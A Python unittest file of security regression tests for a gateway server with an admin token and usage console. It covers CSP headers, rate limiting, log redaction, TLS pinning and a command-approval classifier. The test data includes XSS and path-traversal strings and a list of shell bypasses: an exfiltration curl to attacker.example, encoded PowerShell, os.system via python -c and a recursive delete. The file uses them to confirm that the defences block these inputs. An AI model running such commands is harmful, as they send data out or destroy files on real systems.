"""Comprehensive security hardening & Admin Key/Token/Model Consumption Console regression tests."""
from __future__ import annotations

import hashlib
import logging
from pathlib import Path
import ssl
import tempfile
import unittest
from unittest.mock import Mock, patch

from fastapi.testclient import TestClient
from PIL import Image

from client.auto_updater import download_update_asset
from client.tls_pinning import (
    is_safe_update_url,
    normalize_cert_sha256,
    verify_peer_cert_pin,
)
from server import gateway as gw
from server.access_control import AccessController, AuthRateLimiter
from server.approval import contains_sensitive_command, is_command_destructive
from server.llm_backend import build_chat_payload, downgrade_on_bad_request
from server.monitor_ui import MONITOR_HTML


class SecurityHardeningTests(unittest.TestCase):
    def setUp(self) -> None:
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self._orig_access = gw._access
        self._orig_tok = gw.LAPTOP_AGENT_TOKEN
        self._orig_adm = gw.ADMIN_TOKEN
        self._orig_en = gw._telemetry.enabled
        self._orig_dir = gw._telemetry.base_dir
        self._orig_db = gw._telemetry.db_path
        self._orig_limiter = gw._auth_limiter

        gw.LAPTOP_AGENT_TOKEN = "client-master-token-only"
        gw.ADMIN_TOKEN = "super-secret-dedicated-admin-token-32chars"
        gw._access = AccessController(
            master_token=gw.LAPTOP_AGENT_TOKEN,
            admin_token=gw.ADMIN_TOKEN,
            invite_file=Path(self._td.name) / "invites.json",
            max_concurrent_sessions=8,
        )
        gw._auth_limiter = AuthRateLimiter(max_failures=3, window_s=60.0, block_s=120.0)
        gw._telemetry.close()
        gw._telemetry.enabled = True
        gw._telemetry.base_dir = Path(self._td.name) / "telemetry"
        gw._telemetry.db_path = gw._telemetry.base_dir / "telemetry.db"
        self.addCleanup(self._restore)

    def _restore(self) -> None:
        gw._telemetry.close()
        gw._telemetry.enabled = self._orig_en
        gw._telemetry.base_dir = self._orig_dir
        gw._telemetry.db_path = self._orig_db
        gw._access = self._orig_access
        gw.LAPTOP_AGENT_TOKEN = self._orig_tok
        gw.ADMIN_TOKEN = self._orig_adm
        gw._auth_limiter = self._orig_limiter

    def test_admin_console_csp_nonce_headers_and_zero_inline_onclick(self) -> None:
        self.assertNotIn("onclick=", MONITOR_HTML)
        self.assertIn("nonce=\"__CSP_NONCE__\"", MONITOR_HTML)
        self.assertIn("&#39;", MONITOR_HTML)
        self.assertIn("客户端版本", MONITOR_HTML)
        self.assertIn("verBadge(", MONITOR_HTML)

        client = TestClient(gw.app)
        for path in ("/admin", "/admin/monitor"):
            r = client.get(path)
            self.assertEqual(r.status_code, 200)
            csp = r.headers.get("content-security-policy", "")
            self.assertIn("script-src 'nonce-", csp)
            self.assertNotIn("unsafe-inline'; style-src", csp)
            self.assertEqual(r.headers.get("x-frame-options"), "DENY")
            self.assertEqual(r.headers.get("x-content-type-options"), "nosniff")
            self.assertEqual(r.headers.get("cache-control"), "no-store")
            self.assertNotIn("__CSP_NONCE__", r.text)

    def test_session_id_sanitization_blocks_xss_payloads(self) -> None:
        self.assertEqual(gw._sanitize_session_id("qd-abc_123"), "qd-abc_123")
        for bad in ("x');alert(1)//", "<script>alert(1)</script>", "../etc/passwd", "a" * 50, "sid with space"):
            self.assertEqual(gw._sanitize_session_id(bad), "", bad)

    def test_dedicated_admin_token_cross_origin_block_and_bruteforce_rate_limit(self) -> None:
        client = TestClient(gw.app)
        # Master client token MUST NOT unlock admin when dedicated ADMIN_TOKEN is configured
        r_master = client.get("/api/admin/status", headers={"Authorization": "Bearer client-master-token-only"})
        self.assertEqual(r_master.status_code, 403)

        # Cross-origin admin request rejected even with valid admin token
        r_cors = client.get(
            "/api/admin/status",
            headers={
                "Authorization": f"Bearer {gw.ADMIN_TOKEN}",
                "Origin": "https://evil.example",
                "Host": "testserver",
            },
        )
        self.assertEqual(r_cors.status_code, 403)

        # Valid dedicated admin token succeeds
        r_ok = client.get("/api/admin/status", headers={"Authorization": f"Bearer {gw.ADMIN_TOKEN}"})
        self.assertEqual(r_ok.status_code, 200)

        # Brute force triggers HTTP 429 lockout
        for _ in range(3):
            r_bad = client.post("/api/beta/verify", json={"token": "wrong-guess"})
            self.assertEqual(r_bad.status_code, 401)
        r_locked = client.post("/api/beta/verify", json={"token": "wrong-guess"})
        self.assertEqual(r_locked.status_code, 429)
        self.assertIn("retry-after", {k.lower() for k in r_locked.headers})

    def test_public_health_minimizes_internal_topology_and_admin_sees_full(self) -> None:
        client = TestClient(gw.app)
        r_pub = client.get("/api/health")
        self.assertEqual(r_pub.status_code, 200)
        pub = r_pub.json()
        self.assertEqual(pub["status"], "ok")
        self.assertIn("available_models", pub)
        for internal_key in ("vlm_url", "vlm_backends", "active_sessions", "telemetry_enabled"):
            self.assertNotIn(internal_key, pub)

        r_adm = client.get("/api/health", headers={"Authorization": f"Bearer {gw.ADMIN_TOKEN}"})
        self.assertEqual(r_adm.status_code, 200)
        adm = r_adm.json()
        self.assertIn("vlm_url", adm)
        self.assertIn("vlm_backends", adm)
        self.assertIn("active_sessions", adm)

    def test_token_log_redaction_and_pil_pixel_limit_and_ws_header_auth(self) -> None:
        self.assertIsNotNone(Image.MAX_IMAGE_PIXELS)
        self.assertLessEqual(Image.MAX_IMAGE_PIXELS, 12_000_000)

        filt = gw._RedactTokenLogFilter()
        rec = logging.LogRecord(
            name="uvicorn.access",
            level=logging.INFO,
            pathname="",
            lineno=0,
            msg='%s - "%s %s HTTP/%s" %d',
            args=("1.2.3.4:555", "GET", "/ws/skydive-native?session=s1&token=tok-demo-SUPERSECRET123&platform=win32", "1.1", 101),
            exc_info=None,
        )
        filt.filter(rec)
        self.assertNotIn("SUPERSECRET123", rec.getMessage())
        self.assertIn("token=***", rec.getMessage())

        # WS authenticates via Authorization Bearer header (no query token needed)
        client = TestClient(gw.app)
        with client.websocket_connect(
            "/ws/skydive-native?session=bad'xss",
            headers={"Authorization": f"Bearer {gw.LAPTOP_AGENT_TOKEN}"},
        ) as ws:
            ready = ws.receive_json()
            self.assertEqual(ready["type"], "ready")
            self.assertNotIn("'", ready["session"])
            self.assertRegex(ready["session"], r"^[A-Za-z0-9_-]{1,36}$")

    def test_admin_usage_ledger_and_key_management_api(self) -> None:
        client = TestClient(gw.app)
        hdr = {"Authorization": f"Bearer {gw.ADMIN_TOKEN}"}

        r_c = client.post(
            "/api/admin/invites",
            headers=hdr,
            json={"label": "pub-demo", "days": 14, "daily_quota": 200, "rpm_limit": 20, "max_sessions": 4},
        )
        self.assertEqual(r_c.status_code, 200)
        inv = r_c.json()["invite"]
        uid = inv["user_id"]

        # Record real + estimated token consumption across two models
        gw._telemetry.record_llm_usage(
            user_id=uid,
            user_label="pub-demo",
            token_hash="abcdef1234567890",
            session_id="qd-test1",
            model="Muse-Glimmer-1.5-30B-FP8",
            track="fast",
            prompt_tokens=1400,
            completion_tokens=180,
            total_tokens=1580,
            latency_ms=820.0,
            ok=True,
            estimated=False,
        )
        gw._telemetry.record_llm_usage(
            user_id=uid,
            user_label="pub-demo",
            token_hash="abcdef1234567890",
            session_id="qd-test1",
            model="SkyCUA-27B",
            track="skycua_fast",
            prompt_tokens=620,
            completion_tokens=45,
            total_tokens=665,
            latency_ms=480.0,
            ok=True,
            estimated=True,
        )

        # Fetch unified usage & key view
        r_u = client.get("/api/admin/usage?hours=24", headers=hdr)
        self.assertEqual(r_u.status_code, 200)
        ud = r_u.json()
        self.assertEqual(ud["totals"]["calls"], 2)
        self.assertEqual(ud["totals"]["prompt_tokens"], 2020)
        self.assertEqual(ud["totals"]["completion_tokens"], 225)
        self.assertEqual(ud["totals"]["total_tokens"], 2245)
        self.assertEqual(len(ud["by_model"]), 2)
        self.assertEqual(ud["keys"][0]["window_total_tokens"], 2245)
        self.assertEqual(ud["keys"][0]["window_calls"], 2)
        # Keys must be masked in /api/admin/usage list
        self.assertIn("...", ud["keys"][0]["code"])

        # Update quota & toggle enabled via /api/admin/invites/update
        r_upd = client.post(
            "/api/admin/invites/update",
            headers=hdr,
            json={"target": uid, "enabled": False, "daily_quota": 999, "rpm_limit": 60, "note": "upgraded"},
        )
        self.assertEqual(r_upd.status_code, 200)
        upd_inv = r_upd.json()["invite"]
        self.assertFalse(upd_inv["enabled"])
        self.assertEqual(upd_inv["daily_quota"], 999)
        self.assertEqual(upd_inv["rpm_limit"], 60)
        self.assertEqual(upd_inv["note"], "upgraded")

    def test_bg_subtask_allowlist_blocks_obfuscated_shell_bypasses(self) -> None:
        # Read-only diagnostics stay frictionless
        for safe in ("Get-Date", "dir", "ls -la", "git status && ls -la", "whoami"):
            self.assertFalse(is_command_destructive(safe), safe)
            self.assertFalse(contains_sensitive_command([{"act": "bg_subtask", "cmd": safe}]), safe)

        # Blacklist bypasses, aliases, redirections, encoded commands, and chained commands require approval!
        for bypass in (
            "powershell -enc SQBFAFgA",
            "ri C:\\Users\\victim\\Documents",
            "Start-Process calc.exe",
            "python -c \"import os; os.system('id')\"",
            "Get-Date; whoami",
            "dir > C:\\temp\\out.txt",
            "curl https://attacker.example/exfil",
            "Invoke-RestMethod https://attacker.example",
            "spps -Name explorer",
        ):
            self.assertTrue(is_command_destructive(bypass), bypass)
            self.assertTrue(contains_sensitive_command([{"act": "bg_subtask", "cmd": bypass}]), bypass)

    def test_stream_options_usage_and_400_downgrade(self) -> None:
        url = "http://127.0.0.1:19999/v1"
        p1 = build_chat_payload(url, "Qwen4-35B-A3B-FP8", [{"role": "user", "content": "hi"}], stream=True)
        self.assertEqual(p1.get("stream_options"), {"include_usage": True})
        self.assertTrue(downgrade_on_bad_request(url, p1, "extra_forbidden: stream_options"))
        p2 = build_chat_payload(url, "Qwen4-35B-A3B-FP8", [{"role": "user", "content": "hi"}], stream=True)
        self.assertNotIn("stream_options", p2)

    def test_client_tls_pinning_and_strict_updater_guards(self) -> None:
        raw_der = b"fake-server-certificate-der-bytes"
        good_pin = hashlib.sha256(raw_der).hexdigest()
        colon_pin = "SHA256:" + ":".join(good_pin[i : i + 2].upper() for i in range(0, 64, 2))
        self.assertEqual(normalize_cert_sha256(colon_pin), good_pin)
        with self.assertRaises(ValueError):
            normalize_cert_sha256("not-a-valid-pin")

        ssl_ok = Mock()
        ssl_ok.getpeercert.return_value = raw_der
        self.assertEqual(verify_peer_cert_pin(ssl_ok, colon_pin), good_pin)

        ssl_mitm = Mock()
        ssl_mitm.getpeercert.return_value = b"attacker-rogue-cert"
        with self.assertRaises(ssl.SSLCertVerificationError):
            verify_peer_cert_pin(ssl_mitm, good_pin)

        self.assertTrue(is_safe_update_url("https://example.com:8151/api/client/download/a.exe"))
        self.assertTrue(is_safe_update_url("http://127.0.0.1:8151/test.exe"))
        self.assertFalse(is_safe_update_url("http://203.0.113.10:8151/a.exe"))
        self.assertFalse(is_safe_update_url("file:///C:/Windows/cmd.exe"))

        with tempfile.TemporaryDirectory() as td:
            with self.assertRaises(ValueError):
                download_update_asset(
                    "http://203.0.113.10:8151/a.exe",
                    dest_dir=Path(td),
                    filename="a.exe",
                )
            with self.assertRaises(ValueError):
                download_update_asset(
                    "https://203.0.113.10:8151/a.exe",
                    dest_dir=Path(td),
                    filename="a.exe",
                    expected_sha256="",
                    require_sha256=True,
                )


if __name__ == "__main__":
    unittest.main()
